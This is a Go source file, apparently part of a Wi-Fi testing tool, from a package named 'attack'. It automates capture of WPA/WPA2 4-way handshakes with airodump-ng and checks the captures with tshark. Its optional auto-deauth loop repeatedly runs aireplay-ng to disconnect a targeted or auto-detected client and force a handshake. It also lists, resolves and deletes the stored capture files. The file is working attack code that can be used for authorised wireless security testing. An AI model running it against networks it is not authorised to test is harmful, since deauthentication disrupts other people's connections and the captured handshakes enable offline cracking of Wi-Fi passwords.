package attack

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/addxemmm/wifi-test-tool/internal/job"
	"github.com/addxemmm/wifi-test-tool/internal/sysop"
	"github.com/addxemmm/wifi-test-tool/internal/wifi"
)

// HandshakeRequest configures a WPA/WPA2 4-way handshake capture.
type HandshakeRequest struct {
	Interface  string `json:"interface"`
	BSSID      string `json:"bssid"`
	Channel    int    `json:"channel"`
	Client     string `json:"client,omitempty"`
	TimeoutSec int    `json:"timeout_sec"`
	AutoDeauth bool   `json:"auto_deauth"`
}

// CaptureFile describes a stored pcap in the captures directory.
type CaptureFile struct {
	Name      string    `json:"name"`
	SizeBytes int64     `json:"size_bytes"`
	Modified  time.Time `json:"modified"`
}

var fileNameRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._-]{0,119}$`)

// StartHandshake starts an airodump-ng capture job that looks for a complete
// 4-way handshake, optionally deauthenticating a client to force one.
func (s *Service) StartHandshake(ctx context.Context, req HandshakeRequest) (*job.Job, error) {
	if err := wifi.ValidateInterfaceName(req.Interface); err != nil {
		return nil, err
	}
	bssid, err := wifi.NormalizeMAC(req.BSSID)
	if err != nil {
		return nil, err
	}
	client := ""
	if strings.TrimSpace(req.Client) != "" {
		client, err = wifi.NormalizeMAC(req.Client)
		if err != nil {
			return nil, &wifi.ValidationError{Field: "client", Message: "invalid client MAC address"}
		}
	}
	if !validChannel(req.Channel) {
		return nil, &wifi.ValidationError{Field: "channel", Message: "channel must be 1-14 or a supported 5 GHz channel"}
	}
	timeout := req.TimeoutSec
	if timeout == 0 {
		timeout = 120
	}
	if timeout < 10 || timeout > 1800 {
		return nil, &wifi.ValidationError{Field: "timeout_sec", Message: "timeout_sec must be between 10 and 1800"}
	}
	title := fmt.Sprintf("握手包抓取 %s (ch %d)", bssid, req.Channel)
	return s.jobs.Start(ctx, "handshake", title, "", job.Spec{}, func(runCtx context.Context, j *job.Job) (map[string]any, error) {
		return s.runHandshake(runCtx, j, req, bssid, client, timeout)
	}), nil
}

func validChannel(ch int) bool {
	return (ch >= 1 && ch <= 14) || wifi.Valid5GHzChannels[ch]
}

func (s *Service) runHandshake(runCtx context.Context, j *job.Job, req HandshakeRequest, bssid, client string, timeout int) (map[string]any, error) {
	if err := os.MkdirAll(s.cfg.CapturesDir, 0o755); err != nil {
		return nil, fmt.Errorf("create captures dir: %w", err)
	}
	start := time.Now()
	safe := strings.ReplaceAll(bssid, ":", "")
	prefix := filepath.Join(s.cfg.CapturesDir, fmt.Sprintf("hs-%s-%s", safe, start.Format("20060102-150405")))
	capPath := prefix + "-01.cap"
	baseResult := map[string]any{
		"interface": req.Interface,
		"bssid":     bssid,
		"channel":   req.Channel,
		"client":    client,
		"capture":   filepath.Base(capPath),
		"complete":  false,
	}

	mon, err := wifi.AcquireMonitor(runCtx, s.runner, req.Interface)
	if err != nil {
		return nil, err
	}
	defer mon.Close()
	_ = wifi.SetMonitorChannel(runCtx, s.runner, mon.Name, req.Channel)

	args := []string{"--bssid", bssid, "--channel", strconv.Itoa(req.Channel), "-w", prefix, mon.Name}
	j.Logf("$ %s", sysop.FormatCommand("airodump-ng", args...))
	cmd := sysop.NewCommand(runCtx, []string{"TERM=dumb"}, "airodump-ng", args...)
	cmd.Stdout = j
	cmd.Stderr = j
	if err := cmd.Start(); err != nil {
		return nil, fmt.Errorf("start airodump-ng: %w", err)
	}
	done := make(chan error, 1)
	go func() { done <- cmd.Wait() }()

	exitedEarly := false
	var earlyErr error
	stopCapture := func() {
		sysop.InterruptProcess(cmd)
		select {
		case <-done:
		case <-time.After(3 * time.Second):
			sysop.KillProcess(cmd)
			<-done
		}
	}

	ticker := time.NewTicker(2 * time.Second)
	defer ticker.Stop()
	deadline := time.NewTimer(time.Duration(timeout) * time.Second)
	defer deadline.Stop()
	complete := false
	timedOut := false
	msgs := []int{}
	lastDeauth := time.Time{}

loop:
	for {
		select {
		case waitErr := <-done:
			exitedEarly = true
			earlyErr = waitErr
			break loop
		case <-runCtx.Done():
			stopCapture()
			baseResult["handshake_messages"] = msgs
			return baseResult, runCtx.Err()
		case <-deadline.C:
			timedOut = true
			break loop
		case <-ticker.C:
			if _, statErr := os.Stat(capPath); statErr == nil {
				if m, qerr := EAPOLMessages(runCtx, s.runner, capPath); qerr == nil && len(m) > 0 {
					msgs = m
					if hasCompleteHandshake(m) {
						complete = true
						break loop
					}
				}
			}
			if strings.Contains(j.LogString(), "WPA handshake:") {
				complete = true
				break loop
			}
			if req.AutoDeauth && time.Since(lastDeauth) >= 8*time.Second {
				lastDeauth = time.Now()
				target := client
				if target == "" {
					target = firstClientFromCSV(prefix+"-01.csv", bssid)
				}
				if target == "" {
					j.Logf("[auto-deauth] waiting for an associated client to appear")
				} else {
					dargs := []string{"-0", "3", "-a", bssid, "-c", target, "-D", mon.Name}
					j.Logf("$ %s", sysop.FormatCommand("aireplay-ng", dargs...))
					dres, derr := s.runner.Run(runCtx, 10*time.Second, []string{"TERM=dumb"}, "aireplay-ng", dargs...)
					if derr != nil {
						j.Logf("[auto-deauth] error: %v", derr)
					} else if !dres.OK() {
						j.Logf("[auto-deauth] exit %d: %s", dres.ExitCode, strings.TrimSpace(sysop.TailLines(dres.Combined, 2)))
					}
				}
			}
			j.UpdateResult(map[string]any{
				"capture":            filepath.Base(capPath),
				"complete":           complete,
				"handshake_messages": msgs,
				"elapsed_sec":        int(time.Since(start).Seconds()),
			})
		}
	}
	if !exitedEarly {
		stopCapture()
	}

	// Final evaluation of the capture file.
	if _, statErr := os.Stat(capPath); statErr == nil {
		if m, qerr := EAPOLMessages(context.Background(), s.runner, capPath); qerr == nil && len(m) > 0 {
			msgs = m
			if hasCompleteHandshake(m) {
				complete = true
			}
		}
	}
	if strings.Contains(j.LogString(), "WPA handshake:") {
		complete = true
	}

	if exitedEarly && !complete {
		// airodump-ng normally runs until stopped; an early exit is a failure.
		msg := "airodump-ng exited unexpectedly"
		if earlyErr != nil {
			msg = "airodump-ng exited unexpectedly: " + earlyErr.Error()
		}
		if tail := sysop.TailLines(j.LogString(), 4); tail != "" {
			msg += " — " + tail
		}
		cleanupAirodumpAux(prefix)
		os.Remove(capPath)
		return baseResult, fmt.Errorf("%s", msg)
	}

	cleanupAirodumpAux(prefix)
	var size int64
	if info, statErr := os.Stat(capPath); statErr == nil {
		size = info.Size()
	} else {
		baseResult["capture"] = ""
	}
	// Remove other output files but keep the capture.
	baseResult["capture_bytes"] = size
	baseResult["handshake_messages"] = msgs
	baseResult["complete"] = complete
	baseResult["timed_out"] = timedOut
	baseResult["elapsed_sec"] = int(time.Since(start).Seconds())
	baseResult["monitor_interface"] = mon.Name
	if complete {
		j.Logf("[+] 4-way handshake captured: %s (%d bytes)", filepath.Base(capPath), size)
	} else {
		j.Logf("[-] no complete 4-way handshake captured within %ds", timeout)
	}
	if size == 0 {
		os.Remove(capPath)
		baseResult["capture"] = ""
	}
	return baseResult, nil
}

func cleanupAirodumpAux(prefix string) {
	for _, suffix := range []string{"-01.csv", "-01.kismet.csv", "-01.kismet.netxml", "-01.log.csv"} {
		_ = os.Remove(prefix + suffix)
	}
}

// EAPOLMessages returns the EAPOL key message numbers (1-4) present in a pcap.
func EAPOLMessages(ctx context.Context, runner sysop.Runner, capPath string) ([]int, error) {
	if runner == nil {
		runner = sysop.ExecRunner{}
	}
	res, err := runner.Run(ctx, 15*time.Second, nil, "tshark", "-r", capPath, "-Y", "eapol", "-T", "fields", "-e", "wlan_rsna_eapol.keydes.msgnr")
	if err != nil {
		return nil, err
	}
	if !res.OK() {
		return nil, fmt.Errorf("tshark: %s", strings.TrimSpace(sysop.TailLines(res.Combined, 2)))
	}
	seen := map[int]bool{}
	for _, line := range strings.Split(res.Stdout, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		fields := strings.Fields(line)
		if len(fields) == 0 {
			continue
		}
		if n, convErr := strconv.Atoi(fields[0]); convErr == nil && n >= 1 && n <= 4 {
			seen[n] = true
		}
	}
	out := make([]int, 0, len(seen))
	for n := range seen {
		out = append(out, n)
	}
	sort.Ints(out)
	return out, nil
}

func hasCompleteHandshake(msgs []int) bool {
	if len(msgs) < 4 {
		return false
	}
	want := map[int]bool{1: false, 2: false, 3: false, 4: false}
	for _, m := range msgs {
		if _, ok := want[m]; ok {
			want[m] = true
		}
	}
	for _, seen := range want {
		if !seen {
			return false
		}
	}
	return true
}

// firstClientFromCSV extracts an associated station MAC for bssid from an
// airodump-ng CSV file.
func firstClientFromCSV(path, bssid string) string {
	data, err := os.ReadFile(path)
	if err != nil {
		return ""
	}
	inStationSection := false
	for _, raw := range strings.Split(string(data), "\n") {
		line := strings.TrimSpace(raw)
		if line == "" {
			continue
		}
		if strings.HasPrefix(line, "Station MAC") {
			inStationSection = true
			continue
		}
		if !inStationSection {
			continue
		}
		parts := strings.Split(line, ",")
		if len(parts) < 6 {
			continue
		}
		mac := strings.ToLower(strings.TrimSpace(parts[0]))
		ap := strings.ToLower(strings.TrimSpace(parts[5]))
		if ap == bssid && wifi.ValidateMAC(mac) == nil {
			return mac
		}
	}
	return ""
}

// ListCaptures lists stored capture files, newest first.
func (s *Service) ListCaptures() ([]CaptureFile, error) {
	entries, err := os.ReadDir(s.cfg.CapturesDir)
	if err != nil {
		if os.IsNotExist(err) {
			return []CaptureFile{}, nil
		}
		return nil, err
	}
	out := make([]CaptureFile, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		ext := strings.ToLower(filepath.Ext(e.Name()))
		if ext != ".cap" && ext != ".pcap" && ext != ".pcapng" {
			continue
		}
		info, err := e.Info()
		if err != nil {
			continue
		}
		out = append(out, CaptureFile{Name: e.Name(), SizeBytes: info.Size(), Modified: info.ModTime()})
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Modified.After(out[j].Modified) })
	return out, nil
}

// CapturePath resolves a capture filename inside the captures directory.
func (s *Service) CapturePath(name string) (string, error) {
	if !fileNameRe.MatchString(name) || strings.Contains(name, "..") {
		return "", &wifi.ValidationError{Field: "capture", Message: "invalid capture file name"}
	}
	ext := strings.ToLower(filepath.Ext(name))
	if ext != ".cap" && ext != ".pcap" && ext != ".pcapng" {
		return "", &wifi.ValidationError{Field: "capture", Message: "capture must be a .cap, .pcap or .pcapng file"}
	}
	path := filepath.Join(s.cfg.CapturesDir, name)
	info, err := os.Stat(path)
	if err != nil || info.IsDir() {
		return "", &wifi.ValidationError{Field: "capture", Message: "capture file not found"}
	}
	return path, nil
}

// DeleteCapture removes a stored capture file.
func (s *Service) DeleteCapture(name string) error {
	path, err := s.CapturePath(name)
	if err != nil {
		return err
	}
	return os.Remove(path)
}
